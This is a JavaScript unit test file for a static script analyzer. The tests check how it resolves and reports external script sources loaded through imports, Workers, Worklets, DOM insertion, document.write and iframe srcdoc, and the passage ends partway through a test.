import test from 'node:test';
import assert from 'node:assert/strict';
import { analyzeSync as analyze, beautify, decodeStaticStrings, formatReadable } from '../src/index.js';
import { formatInWorker } from '../bin/format-host.js';

test('external scripts limit confidence without changing the parse result or inline findings', () => {
  const external = '<script type="module" src="/assets/app.js"></script>';
  const externalOnly = analyze(external);
  assert.equal(externalOnly.metadata.parsed, true);
  assert.equal(externalOnly.risk, 'none');
  assert.equal(externalOnly.verdict.confidence, 'medium');
  assert.deepEqual(externalOnly.input.externalScripts, ['/assets/app.js']);
  assert.match(externalOnly.verdict.reasons.join(), /external script contents were not analyzed/i);

  const mixed = analyze(`${external}<script>fetch("https://example.test/status")</script>${external}`);
  assert.equal(mixed.metadata.parsed, true);
  assert.equal(mixed.verdict.confidence, 'medium');
  assert.deepEqual(mixed.input.externalScripts, ['/assets/app.js']);
  assert.ok(mixed.findings.some(({ id }) => id === 'network-request'));

  const broken = analyze(`${external}<script>let = (</script>`);
  assert.equal(broken.metadata.parsed, false);
  assert.equal(broken.verdict.confidence, 'low');
  assert.match(broken.verdict.reasons.join(), /external script contents were not analyzed/i);
});

test('static imports and reexports are listed as unanalyzed dependencies', () => {
  const source = `
    import "./setup.js";
    import client from "@example/client";
    export { client };
    export { default as config } from "/config.js";
    export * from "https://cdn.example.test/helpers.js";
    export * as setup from "./setup.js";
  `;
  const report = analyze(source);
  assert.equal(report.metadata.parsed, true);
  assert.equal(report.risk, 'none');
  assert.equal(report.verdict.confidence, 'medium');
  assert.match(report.verdict.reasons.join(), /external script contents were not analyzed/i);
  assert.deepEqual(report.input.externalScripts, ['./setup.js', '@example/client', '/config.js', 'https://cdn.example.test/helpers.js']);
});

test('inline module dependencies are deduplicated with markup references', () => {
  const page = '<script src="/setup.js"></script><script type="module">' +
    'import "/setup.js"; export * from "./helpers.js"; fetch("https://example.test/status");</script>';
  const report = analyze(page);
  assert.equal(report.metadata.parsed, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.deepEqual(report.input.externalScripts, ['/setup.js', './helpers.js']);
  assert.ok(report.findings.some(({ id }) => id === 'network-request'));

  const broken = analyze(`${page}<script>let = (</script>`);
  assert.equal(broken.verdict.confidence, 'low');
  assert.deepEqual(broken.input.externalScripts, report.input.externalScripts);
});

test('resolved dynamic imports contribute to external coverage and preserve remote findings', () => {
  const report = analyze(`
    import './setup.js';
    import('./setup.js');
    import('./literal.js');
    const folder = './features/';
    import(folder + 'menu.js');
    import('https://cdn.example.test/feature.js');
  `);
  assert.equal(report.metadata.parsed, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.match(report.verdict.reasons.join(), /external script contents were not analyzed/i);
  assert.deepEqual(report.input.externalScripts, ['./setup.js', './literal.js', './features/menu.js', 'https://cdn.example.test/feature.js']);
  assert.ok(report.findings.some(({ id }) => id === 'remote-import'));
});

test('dynamic imports resolved in a rewritten layer contribute to external coverage', () => {
  const layer = `const table = { abcde: function(a, b) { return a + b; } };
    import(table.abcde('./', 'setup.js'));`;
  const report = analyze(`eval(${JSON.stringify(layer)})`);
  assert.deepEqual(report.input.externalScripts, ['./setup.js']);
  assert.match(report.verdict.reasons.join(), /external script contents were not analyzed/i);
  assert.equal(report.input.unresolvedDynamicImports, undefined);
  assert.doesNotMatch(report.verdict.reasons.join(), /import\(\) destination could not be resolved/i);
});

test('resolved script targets share a deduplicated report-wide text budget', () => {
  const target = (name) => `"./" + "x".repeat(400000) + "/${name}.js"`;
  const scripts = [
    `<script>new Worker(${target('one')});</script>`,
    `<script>import(${target('one')});</script>`,
    `<script>importScripts(${target('two')});</script>`,
    `<script>new SharedWorker(${target('three')});</script>`,
  ];
  const report = analyze(`${scripts.join('')}<script>import("./end.js");</script>`);
  assert.deepEqual(report.input.externalScripts.map((target) => target.slice(target.lastIndexOf('/') + 1)), ['one.js', 'two.js', 'end.js']);
  assert.equal(report.input.externalScriptsTruncated, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.match(report.verdict.reasons.join(), /resolved script specifier limit/i);
});

test('browser workers with resolved targets contribute to external script coverage', () => {
  const report = analyze(`
    import('./setup.js');
    new Worker('./setup.js');
    new SharedWorker('https://cdn.example.test/shared.js');
    const Start = window['Wor' + 'ker'];
    const folder = './features/';
    new Start(folder + 'menu.js');
  `);
  assert.equal(report.metadata.parsed, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.deepEqual(report.input.externalScripts, ['./setup.js', 'https://cdn.example.test/shared.js', './features/menu.js']);
  assert.match(report.verdict.reasons.join(), /external script contents were not analyzed/i);
});

test('worker URLs relative to import.meta.url retain their statically resolved specifiers', () => {
  const report = analyze(`
    new Worker(new URL('./jobs.js', import.meta.url), { type: 'module' });
    const Start = self.SharedWorker;
    const folder = '../features/';
    new Start(new globalThis.URL(folder + 'menu.js', import.meta['url']));
    new SharedWorker(new URL('https://cdn.example.test/shared.js', import.meta.url));
    new Worker('./jobs.js');
  `);
  assert.equal(report.metadata.parsed, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.deepEqual(report.input.externalScripts, ['./jobs.js', '../features/menu.js', 'https://cdn.example.test/shared.js']);
  assert.match(report.verdict.reasons.join(), /external script contents were not analyzed/i);
});

test('worker URL coverage requires real constructors, a known specifier and the module URL base', () => {
  const report = analyze(`
    function start(URL) { new Worker(new URL('./local-url.js', import.meta.url)); }
    function startLocal(SharedWorker) { new SharedWorker(new URL('./local-worker.js', import.meta.url)); }
    function startWithLocalHost(window) { new Worker(new window.URL('./local-host.js', import.meta.url)); }
    new Worker(new URL('./other-base.js', document.baseURI));
    new SharedWorker(new URL(modulePath, import.meta.url));
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedWorkerScripts, true);
  assert.equal(report.verdict.confidence, 'medium');
});

test('script coverage resolves stable module-relative URL aliases across loaders', () => {
  const report = analyze(`
    const folder = './features/';
    const worker = new URL(folder + 'worker.js', import.meta.url);
    const alias = worker;
    new Worker(alias);
    new SharedWorker(alias);
    navigator.serviceWorker.register(alias);
    const script = document.createElement('script');
    script.src = alias;
    document.head.append(script);
    const feature = new globalThis.URL('../feature.js', import.meta['url']);
    import(feature);
    import(new URL('./inline.js', import.meta.url));
    importScripts(alias, new URL('./helper.js', import.meta.url));
  `);
  assert.deepEqual(report.input.externalScripts, ['./features/worker.js', '../feature.js', './inline.js', './helper.js']);
  assert.equal(report.input.unresolvedWorkerScripts, undefined);
  assert.equal(report.input.unresolvedDynamicImports, undefined);
  assert.equal(report.input.unresolvedImportScripts, undefined);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
  assert.equal(report.verdict.confidence, 'medium');
});

test('script coverage resolves absolute URL objects, static bases and stable href aliases', () => {
  const report = analyze(`
    new Worker(new URL('HTTPS://EXAMPLE.TEST:443/worker.js'));
    new Worker(new URL('https://example.test/optional.js', undefined));
    new Worker(new URL(...['https://example.test/sparse.js',,]));
    const base = 'https://example.test/' + 'features/';
    const MakeURL = window.URL;
    const module = new MakeURL(...['../paint.js', base]);
    CSS.paintWorklet.addModule(module);
    const href = module['hr' + 'ef'];
    importScripts(href);
    const service = new URL('./service.js', base);
    navigator.serviceWorker.register(service.href);
    const script = document.createElement('script');
    script.src = new URL('./dom.js', base).href;
    document.head.append(script);
    const relative = new URL('./module.js', import.meta.url);
    import(relative.href);
    importScripts(new URL('http:relative.js', import.meta.url).href);
  `);
  assert.deepEqual(report.input.externalScripts, [
    'https://example.test/worker.js', 'https://example.test/optional.js', 'https://example.test/sparse.js',
    'https://example.test/paint.js', 'https://example.test/features/service.js', './module.js', 'http:relative.js',
    'https://example.test/features/dom.js',
  ]);
  assert.equal(report.input.unresolvedWorkerScripts, undefined);
  assert.equal(report.input.unresolvedWorkletModules, undefined);
  assert.equal(report.input.unresolvedImportScripts, undefined);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
  assert.equal(report.input.unresolvedDynamicImports, undefined);
  assert.equal(report.verdict.confidence, 'medium');
});

test('static URL coverage leaves invalid, opaque and shadowed constructors unresolved', () => {
  for (const expression of [
    `new URL('./relative.js')`,
    `new URL('https://example.test/worker.js', 'invalid base')`,
    `new URL('https://example.test/worker.js', null)`,
    `new URL('./dynamic.js', document.baseURI).href`,
    `new URL('https://[invalid', import.meta.url).href`,
    `new URL(runtimePath, 'https://example.test/')`,
    `new URL(...runtimeArgs)`,
  ]) {
    const report = analyze(`new Worker(${expression});`);
    assert.deepEqual(report.input.externalScripts, [], expression);
    assert.equal(report.input.unresolvedWorkerScripts, true, expression);
  }
  for (const source of [
    `function run(URL) { new Worker(new URL('https://example.test/worker.js').href); }`,
    `window.URL = Replacement; new Worker(new window.URL('https://example.test/worker.js'));`,
  ]) {
    const report = analyze(source);
    assert.deepEqual(report.input.externalScripts, [], source);
    assert.equal(report.input.unresolvedWorkerScripts, true, source);
  }
});

test('URL object and searchParams mutations also invalidate absolute URLs and href aliases', () => {
  const report = analyze(`
    const worker = new URL('https://example.test/worker.js');
    const alias = worker;
    alias.pathname = runtimePath;
    new Worker(worker.href);
    const helper = new URL('./helper.js', 'https://example.test/');
    const params = helper.searchParams;
    params.set('mode', 'preview');
    importScripts(helper);
    const worklet = new URL('./paint.js', import.meta.url);
    const href = worklet.href;
    worklet.searchParams.append('mode', 'preview');
    CSS.paintWorklet.addModule(href);
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedWorkerScripts, true);
  assert.equal(report.input.unresolvedImportScripts, true);
  assert.equal(report.input.unresolvedWorkletModules, true);
});

test('module-relative URL script coverage keeps unstable or unknown destinations unresolved', () => {
  const report = analyze(`
    import(early);
    const early = new URL('./early.js', import.meta.url);
    let changed = new URL('./old.js', import.meta.url);
    changed = new URL('./new.js', import.meta.url);
    import(changed);
    const mutated = new URL('./outdated.js', import.meta.url);
    const other = mutated;
    other.pathname = '/runtime.js';
    importScripts(mutated);
    const query = new URL('./query.js', import.meta.url);
    query.searchParams.set('mode', 'preview');
    importScripts(query);
    const aliasedQuery = new URL('./aliased-query.js', import.meta.url);
    const params = aliasedQuery.searchParams;
    params.append('mode', 'preview');
    importScripts(aliasedQuery);
    function load(URL) {
      const local = new URL('./local.js', import.meta.url);
      import(local);
    }
    const differentBase = new URL('./other.js', document.baseURI);
    importScripts(differentBase);
    const unknown = new URL(runtimePath, import.meta.url);
    new Worker(unknown);
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedWorkerScripts, true);
  assert.equal(report.input.unresolvedDynamicImports, true);
  assert.equal(report.input.unresolvedImportScripts, true);
  assert.equal(report.verdict.confidence, 'medium');
});

test('shadowed worker constructors leave external coverage alone', () => {
  const report = analyze(`
    class Worker {} new Worker('./local.js');
    function launch(SharedWorker) { new SharedWorker(modulePath); }
    function configure(window) { new window.Worker(modulePath); }
    new globalThis.SharedWorker();
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedWorkerScripts, undefined);
  assert.equal(report.verdict.confidence, 'high');
});

test('browser Service Worker registration contributes known and unknown destinations', () => {
  const report = analyze(`
    navigator.serviceWorker.register('./setup.js');
    const service = window.navigator['service' + 'Worker'];
    service.register(new URL('./' + 'jobs.js', import.meta.url));
    service.register(workerPath);
    function local(navigator) { navigator.serviceWorker.register('./local.js'); }
    const mock = { serviceWorker: { register() {} } };
    mock.serviceWorker.register('./mock.js');
  `);
  assert.equal(report.metadata.parsed, true);
  assert.deepEqual(report.input.externalScripts, ['./setup.js', './jobs.js']);
  assert.equal(report.input.unresolvedWorkerScripts, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.ok(report.verdict.reasons.some((reason) => /Service Worker destination could not be resolved/i.test(reason)));
});

test('native audio and paint Worklets contribute module destinations through stable receivers', () => {
  const report = analyze(`
    new AudioContext().audioWorklet.addModule('./audio.js');
    const { OfflineAudioContext: Offline } = window;
    const context = new Offline(1, 256, 44100);
    const { ['audio' + 'Worklet']: audio } = context;
    const offlineURL = new URL('./offline.js', import.meta.url);
    audio.addModule(...[], ...[offlineURL], ...runtimeOptions);
    const styles = globalThis.CSS;
    const { paintWorklet: paint } = styles;
    paint['add' + 'Module']('./paint.js');
  `);
  assert.deepEqual(report.input.externalScripts, ['./audio.js', './offline.js', './paint.js']);
  assert.equal(report.input.unresolvedWorkletModules, undefined);
  assert.equal(report.verdict.confidence, 'medium');
});

test('indeterminate Worklet module destinations are tracked separately from workers', () => {
  for (const source of [
    `new AudioContext().audioWorklet.addModule(runtimePath);`,
    `new OfflineAudioContext(1, 256, 44100).audioWorklet.addModule(...paths, './not-necessarily-first.js');`,
    `CSS.paintWorklet.addModule(...[, './not-first.js']);`,
    `const url = new URL('./paint.js', import.meta.url); url.pathname = runtimePath; CSS.paintWorklet.addModule(url);`,
    `eval(${JSON.stringify('CSS.paintWorklet.addModule(runtimePath);')});`,
  ]) {
    const report = analyze(source);
    assert.deepEqual(report.input.externalScripts, [], source);
    assert.equal(report.input.unresolvedWorkletModules, true, source);
    assert.equal(report.input.unresolvedWorkerScripts, undefined, source);
    assert.equal(report.verdict.confidence, 'medium', source);
  }
});

test('Worklet coverage requires native receivers and a supplied module argument', () => {
  const report = analyze(`
    function local(AudioContext, OfflineAudioContext, CSS, window) {
      new AudioContext().audioWorklet.addModule('./local-audio.js');
      new OfflineAudioContext(1, 256, 44100).audioWorklet.addModule(runtimePath);
      CSS.paintWorklet.addModule(runtimePath);
      new window.AudioContext().audioWorklet.addModule(runtimePath);
      window.CSS.paintWorklet.addModule('./local-paint.js');
    }
    function fakeGlobals(globalThis) { globalThis.CSS.paintWorklet.addModule(runtimePath); }
    const mock = { audioWorklet: { addModule() {} }, paintWorklet: { addModule() {} } };
    mock.audioWorklet.addModule(runtimePath);
    mock.paintWorklet.addModule('./mock.js');
    let changed = CSS.paintWorklet;
    changed = mock.paintWorklet;
    changed.addModule(runtimePath);
    new AudioContext().audioWorklet.addModule();
    CSS.paintWorklet.addModule(...[]);
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedWorkletModules, undefined);
  assert.equal(report.verdict.confidence, 'high');

  const replaced = analyze(`
    globalThis.CSS = mock;
    window.AudioContext = LocalContext;
    CSS.paintWorklet.addModule(runtimePath);
    new window.AudioContext().audioWorklet.addModule('./replacement.js');
  `);
  assert.deepEqual(replaced.input.externalScripts, []);
  assert.equal(replaced.input.unresolvedWorkletModules, undefined);
});

test('worker loaders resolve the first argument after expanding literal array spreads', () => {
  const report = analyze(`
    const { Worker: Start } = globalThis;
    new Start(...['./worker.js', { type: 'module' }]);
    const shared = new URL('./shared.js', import.meta.url);
    new SharedWorker(...[...[], shared], ...runtimeOptions);
    navigator.serviceWorker.register(...[], ...['./service.js', { scope: './' }]);
    function local(Worker, SharedWorker, navigator) {
      new Worker(...['./local-worker.js']);
      new SharedWorker(...['./local-shared.js']);
      navigator.serviceWorker.register(...['./local-service.js']);
    }
  `);
  assert.deepEqual(report.input.externalScripts, ['./worker.js', './shared.js', './service.js']);
  assert.equal(report.input.unresolvedWorkerScripts, undefined);
  assert.equal(report.verdict.confidence, 'medium');
});

test('worker loader spreads keep unknown first positions and array holes', () => {
  for (const source of [
    `new Worker(...runtimeArgs, './not-necessarily-first.js');`,
    `new SharedWorker(...[, './not-first.js']);`,
    `const args = ['./service.js']; navigator.serviceWorker.register(...args);`,
  ]) {
    const report = analyze(source);
    assert.deepEqual(report.input.externalScripts, [], source);
    assert.equal(report.input.unresolvedWorkerScripts, true, source);
  }
});

test('empty literal spreads contribute no script arguments to browser loaders', () => {
  const report = analyze(`
    new Worker(...[]);
    new SharedWorker(...[...[]]);
    navigator.serviceWorker.register(...[]);
    importScripts(...[...[]]);
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedWorkerScripts, undefined);
  assert.equal(report.input.unresolvedImportScripts, undefined);
  assert.equal(report.verdict.confidence, 'high');
});

test('stable one-level browser loader destructuring preserves destinations', () => {
  const report = analyze(`
    const root = globalThis;
    const { ['Wor' + 'ker']: Start, SharedWorker } = root;
    const launch = Start;
    new launch('./worker.js');
    new SharedWorker('./shared.js');
    const { importScripts: load } = self;
    load('./helper.js', helperPath);
    const browser = window.navigator;
    const { serviceWorker: service } = browser;
    const registration = service;
    registration.register(new URL('./sw.js', import.meta.url));
    registration.register(workerPath);
  `);
  assert.deepEqual(report.input.externalScripts, ['./worker.js', './shared.js', './helper.js', './sw.js']);
  assert.equal(report.input.unresolvedWorkerScripts, true);
  assert.equal(report.input.unresolvedImportScripts, true);
  assert.equal(report.verdict.confidence, 'medium');
});

test('loader destructuring requires a stable binding from a browser receiver', () => {
  const report = analyze(`
    new Before('./early.js');
    const { Worker: Before } = globalThis;
    function local(globalThis, self, navigator) {
      const { Worker } = globalThis;
      const { importScripts: load } = self;
      const { serviceWorker } = navigator;
      new Worker(path);
      load(path);
      serviceWorker.register(path);
    }
    const mock = { Worker: class {}, serviceWorker: { register() {} } };
    const { Worker: Local, serviceWorker } = mock;
    new Local(path);
    serviceWorker.register(path);
    let { Worker: Changed } = self;
    Changed = Local;
    new Changed(path);
    let { importScripts: load } = self;
    ({ load } = mock);
    load(path);
    const { SharedWorker: Default = Local } = self;
    new Default(path);
    const { ...Rest } = self;
    new Rest(path);
    const { serviceWorker: { register } } = navigator;
    register(path);
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedWorkerScripts, undefined);
  assert.equal(report.input.unresolvedImportScripts, undefined);
  assert.equal(report.verdict.confidence, 'high');
});

test('an unknown destination through a destructured worker alias limits coverage', () => {
  const report = analyze(`const { SharedWorker: Share } = self; new Share(workerPath);`);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedWorkerScripts, true);
  assert.equal(report.verdict.confidence, 'medium');
});

test('scripts with DOM insertion evidence contribute destinations from src properties and attributes', () => {
  const report = analyze(`
    const one = document.createElement('script');
    one.src = './setup.js';
    document.head.appendChild(one);
    const two = document.createElement('script');
    const alias = two;
    alias.setAttribute('s' + 'rc', './' + 'helpers.js');
    const parent = document.body;
    parent.append(two);
    const late = document.createElement('script');
    document.head.appendChild(late);
    late.src = runtimePath;
  `);
  assert.deepEqual(report.input.externalScripts, ['./setup.js', './helpers.js']);
  assert.equal(report.input.unresolvedDOMScripts, true);
  assert.equal(report.verdict.confidence, 'medium');
  assert.match(report.verdict.reasons.join(), /DOM script destination could not be resolved/i);
});

test('DOM script coverage requires a browser script element and a recognized insertion', () => {
  const report = analyze(`
    const detached = document.createElement('script');
    detached.src = unknownPath;
    const fakeParent = { appendChild() {} };
    fakeParent.appendChild(detached);
    function attach(document) {
      const fakeScript = document.createElement('script');
      fakeScript.src = './fake.js';
      globalThis.document.head.appendChild(fakeScript);
    }
    const data = document.createElement('script');
    data.type = 'application/json';
    data.src = './settings.json';
    document.head.appendChild(data);
    const empty = document.createElement('script');
    empty.src = '';
    document.head.appendChild(empty);
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
  assert.equal(report.verdict.confidence, 'high');
});

test('document writes report external scripts from strings resolved within one call', () => {
  const report = analyze(`
    document.write('<script src="./widget.js"></script>');
    const doc = window.document;
    const name = './helpers.js';
    doc.writeln('<scr', 'ipt type="module" src="', name, '"></script>');
    doc['wr' + 'ite']('<script src="./widget.js"></script>', '<script src="./a&amp;b.js"></script>');
    doc.write('<title><script src="./title.js"></script><!--</title><script src="./after-title.js"></script>');
  `);
  assert.deepEqual(report.input.externalScripts, ['./widget.js', './helpers.js', './a&b.js', './after-title.js']);
  assert.equal(report.verdict.confidence, 'medium');
  assert.match(report.verdict.reasons.join(), /External script contents were not analyzed/);
});

test('document writes expand nested literal spreads and preserve sparse array positions', () => {
  const report = analyze(`
    document.write(...['<script src="./literal.js"></script>']);
    const doc = window.document;
    doc.writeln('<scr', ...['ipt src="./nested.js"', ...['></script>']]);
    doc.write(...['<script src="./', , null, '.js"></script>']);
    doc.write(...['<iframe srcdoc="&lt;script src=&quot;./frame.js&quot;&gt;&lt;/script&gt;"></iframe>']);
  `);
  assert.deepEqual(report.input.externalScripts, ['./literal.js', './nested.js', './undefinednull.js', './frame.js']);
  assert.equal(report.input.unresolvedDocumentWrite, undefined);
  assert.equal(report.verdict.confidence, 'medium');
});

test('document write coverage excludes shadowed receivers and arguments outside one resolved call', () => {
  const report = analyze(`
    function fake(document) { document.write(...runtimeParts, '<script src="./local.js"></script>'); }
    document.write(...[]);
    document.writeln(...[...[]]);
    document.write('<!-- <script src="./comment.js"></script> -->');
    document.writeln('<script type="application/json" src="./settings.json"></script>');
    document.write('<script src="./incomplete.js');
    document.write('<noscript><script src="./noscript.js"></script></noscript>');
    document.write('<scr');
    document.write('ipt src="./split.js"></script>');
    document.body.innerHTML = '<script src="./inner.js"></script>';
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
  assert.equal(report.input.unresolvedDocumentWrite, undefined);
  assert.equal(report.input.incompleteGeneratedHTML, true);
  assert.equal(report.verdict.confidence, 'medium');
});

test('document write coverage flags calls whose arguments cannot be assembled', () => {
  for (const source of [
    `document.write('<script src="./', runtimePath, '"></script>');`,
    `document.writeln(...runtimeParts, '<script src="./candidate.js"></script>');`,
    `document.write(...[${Array(256).fill("' '").join(',')}]);`,
    `eval(${JSON.stringify('document.write(runtimeMarkup);')});`,
  ]) {
    const report = analyze(source);
    assert.deepEqual(report.input.externalScripts, []);
    assert.equal(report.input.unresolvedDocumentWrite, true);
    assert.equal(report.verdict.confidence, 'medium');
  }
});

test('document write coverage bounds the total markup scanned', () => {
  const report = analyze(`
    const padding = ' '.repeat(400000);
    document.write(padding, '<script src="./first.js"></script>');
    document.write(...[padding, '<script src="./second.js"></script>']);
    document.write(padding, '<script src="./too-late.js"></script>');
  `);
  assert.deepEqual(report.input.externalScripts, ['./first.js', './second.js']);
  assert.match(report.verdict.reasons.join(), /analysis budget ran out/i);
});

test('static fragment insertions report external scripts from iframe srcdoc', () => {
  const frame = (file) => JSON.stringify(`<iframe srcdoc="&lt;script src=&quot;./${file}.js&quot;&gt;&lt;/script&gt;"></iframe>`);
  const report = analyze(`
    const body = document.body;
    body.innerHTML = ${frame('inner')};
    document.querySelector('#anchor').outerHTML = ${frame('outer')};
    document.querySelector('section').insertAdjacentHTML('BeforeEnd', ${frame('inside')});
    document.getElementById('anchor').insertAdjacentHTML('afterend', ${frame('sibling')});
  `);
  assert.deepEqual(report.input.externalScripts, ['./inner.js', './outer.js', './inside.js', './sibling.js']);
  assert.equal(report.verdict.confidence, 'medium');
});

test('fragment coverage requires a recognizable HTML insertion', () => {
  const frame = JSON.stringify('<iframe srcdoc="&lt;script src=&quot;./unused.js&quot;&gt;&lt;/script&gt;"></iframe>');
  const report = analyze(`
    const detached = document.createElement('div');
    detached.innerHTML = ${frame};
    detached.outerHTML = ${frame};
    detached.insertAdjacentHTML('beforeend', ${frame});
    document.querySelector('template').innerHTML = ${frame};
    document.querySelector('textarea').innerHTML = ${frame};
    document.scripts.item(0).innerHTML = ${frame};
    document.scripts[0].insertAdjacentHTML('beforeend', ${frame});
    document.querySelector('svg').querySelector('section').innerHTML = ${frame};
    document.documentElement.outerHTML = ${frame};
    document.documentElement.insertAdjacentHTML('beforebegin', ${frame});
    document.body.insertAdjacentHTML('invalid', ${frame});
    document.body.insertAdjacentHTML(runtimePosition, ${frame});
    function shadow(document) { document.body.innerHTML = ${frame}; }
  `);
  assert.deepEqual(report.input.externalScripts, []);
  assert.equal(report.input.unresolvedIframeSrcdoc, undefined);
  assert.equal(report.verdict.confidence, 'high');
});

test('fragment coverage skips inactive iframe markup and keeps active srcdoc references', () => {
  const frame = (file, attributes = '') => `<iframe ${attributes} srcdoc="&lt;script src=&quot;./${file}.js&quot;&gt;&lt;/script&gt;"></iframe>`;
  const markup = [
    `<template><template>${frame('template')}</template>${frame('outer-template')}</template>`,
    `<textarea>${frame('text')}</textarea>`,
    `<svg>${frame('foreign')}</svg>`,
    frame('sandboxed', 'sandbox="allow-forms"'),
    frame('sandboxed-entity', 'sandbox="allow-scripts&nbsp;allow-forms"'),
    frame('allowed', 'sandbox="allow-forms ALLOW-SCRIPTS"'),
    frame('ordinary'),
    '<iframe srcdoc="&lt;script src=&quot;./unclosed-script.js&quot;&gt;"></iframe>',
    '<style>' + frame('unclosed-text'),
  ].join('');
  const report = analyze(`
    document.body.innerHTML = ${JSON.stringify(markup)};
    document.body.innerHTML = ${JSON.stringify(frame('unclosed-frame').replace('</iframe>', '') + frame('iframe-text'))};
  `);
  assert.deepEqual(report.input.externalScripts, ['./allowed.js', './ordinary.js', './unclosed-frame.js']);
  assert.equal(report.verdict.confidence, 'medium');
});

test('fragment srcdoc coverage shares the document write markup budget', () => {
  const report = analyze(`
    const padding = ' '.repeat(400000);
    document.write(padding, '<script src="./first.js"></script>');
    document.write(padding, '<script src="./second.js"></script>');
    document.body.innerHTML = padding + '<iframe srcdoc="&lt;script src=&quot;./too-late.js&quot;&gt;&lt;/script&gt;"></iframe>';
  `);
  assert.deepEqual(report.input.externalScripts, ['./first.js', './second.js']);
  assert.match(report.verdict.reasons.join(), /analysis budget ran out/i);
});

test('DOM inline classic scripts analyze the effective text write with its own origin', () => {
  const source = `const script = document.createElement('script');
script.text = "import('./old.js')";
script.textContent = "import('./current.js')";
document.head.append(script);
script.text = "import('./later.js')";
const second = document.createElement('script');
second.text = "import('./current.js')";
document.head.append(second);
if (moveAgain) document.body.append(script);`;
  const report = analyze(source);
  assert.deepEqual(report.input.externalScripts, ['./current.js']);
  const [layer] = report.deobfuscated.layers;
  assert.equal(report.deobfuscated.layers.length, 1);
  assert.deepEqual(layer.origins.map(({ via, line }) => [via, line]), [['script.textContent', 3], ['script.text', 7]]);
  assert.match(source.slice(layer.origins[0].start, layer.origins[0].end), /^script\.textContent/);
});

test('DOM inline scripts respect the effective classic type and presence of src at insertion', () => {
  const report = analyze(`
    const blocked = document.createElement('script');
    blocked.text = "import('./blocked.js')";
    blocked.src = '';
    document.head.append(blocked);
    const external = document.createElement('script');
    external.text = runtimeText;
    external.src = './external.js';
    document.head.append(external);
    const inert = document.createElement('script');
    inert.type = 'application/json';
    inert.text = runtimeText;
    document.head.append(inert);
    const enabled = document.createElement('script');
    enabled.type = 'application/json';
    enabled.setAttribute('src', '');
    enabled.text = "import('./enabled.js')";
    enabled.removeAttribute('src');
    enabled.removeAttributeNS(null, 'type');
    document.head.append(enabled);
    const cleared = document.createElement('script');
    cleared.text = runtimeText;
    cleared.textContent = null;
    document.head.append(cleared);
    const detached = document.createElement('script');
    detached.text = runtimeText;
  `);
  assert.deepEqual(report.input.externalScripts, ['./external.js', './enabled.js']);
  assert.equal(report.input.unresolvedDOMInlineScripts, undefined);
  assert.equal(report.deobfuscated.layers.length, 1);
});

test('DOM inline scripts with uncertain writes do not analyze stale text', () => {
  for (const change of [
    'script.text++', 'configure(script)', 'if (enabled) script.textContent = runtimeText',
    'if (enabled) document.body.append(script)',
  ]) {
    const report = analyze(`
      const script = document.createElement('script');
      script.text = "import('./stale.js')";
      ${change};
      document.head.append(script);
    `);
    assert.deepEqual(report.input.externalScripts, [], change);
    assert.equal(report.deobfuscated.layers.length, 0, change);
    assert.equal(report.input.unresolvedDOMInlineScripts, true, change);
  }
});

test('DOM inline text methods compose in order up to direct and fragment connection', () => {
  const report = analyze(`
    const classic = document.createElement('script');
    classic.textContent = "'./classic.js'";
    classic.prepend("(", " ");
    classic.prepend("import");
    classic.append(");");
    document.head.append(classic);
    classic.replaceChildren("import('./late-classic.js')");

    const fragment = document.createDocumentFragment();
    const module = document.createElement('script');
    module.type = 'application/json';
    module.src = '';
    module.text = "import './stale.js';";
    fragment.append(module);
    module.replaceChildren("import '");
    module.append(...["./module.js", "';"]);
    module.type = 'module';
    module.removeAttribute('src');
    document.head.append(fragment);
    module.prepend("import './late-module.js';");
  `);
  assert.deepEqual(report.input.externalScripts, ['./classic.js', './module.js']);
  assert.deepEqual(report.deobfuscated.layers.map(({ via, originalCode }) => [via, originalCode]), [
    ['script.append', "import( './classic.js');"],
    ['script.append', "import './module.js';"],
  ]);
  assert.equal(report.input.unresolvedDOMInlineScripts, undefined);
});

test('DOM inline layers use ordered native Text nodes and ignore comments', () => {
  const report = analyze(`
    const fragment = document.createDocumentFragment();
    const script = document.createElement('script');
    script.type = 'module';
    const opening = document.createTextNode("import '");
    const alias = opening;
    const old = document.createTextNode('./old.js');
    const tail = document.createTextNode("';");
    const note = document.createComment("import './comment.js';");
    script.appendChild(tail);
    script.insertBefore(old, tail);
    script.prepend(...[opening, note]);
    script.replaceChild(document.createTextNode('./current.js'), old);
    script.removeChild(note);
    script.prepend(alias);
    fragment.appendChild(script);
    document.head.appendChild(fragment);
    if (enabled) script.replaceChildren(document.createTextNode("import './late.js';"));
  `);
  assert.deepEqual(report.input.externalScripts, ['./current.js']);
  assert.equal(report.deobfuscated.layers[0].originalCode, "import './current.js';");
  assert.equal(report.input.unresolvedDOMInlineScripts, undefined);
});

test('DOM inline layers mark unsupported node mutations partial without stale text', () => {
  for (const change of [
    'script.appendChild(runtimeNode)',
    'script.insertBefore(document.createTextNode(" "), runtimeNode)',
    'script.removeChild(runtimeNode)',
    'script.replaceChildren(text); text.data = runtimeText',
    'script.replaceChildren(text); consume(text)',
    'script.replaceChildren(text); document.body.appendChild(text)',
    'script.replaceChildren(text); const aliases = [text]; aliases[0].data = runtimeText',
    'const comment = document.createComment("marker"); script.append(comment); comment.before(runtimeText)',
  ]) {
    const report = analyze(`
      const script = document.createElement('script');
      const text = document.createTextNode("import('./stale-node.js')");
      script.text = "import('./stale.js')";
      ${change};
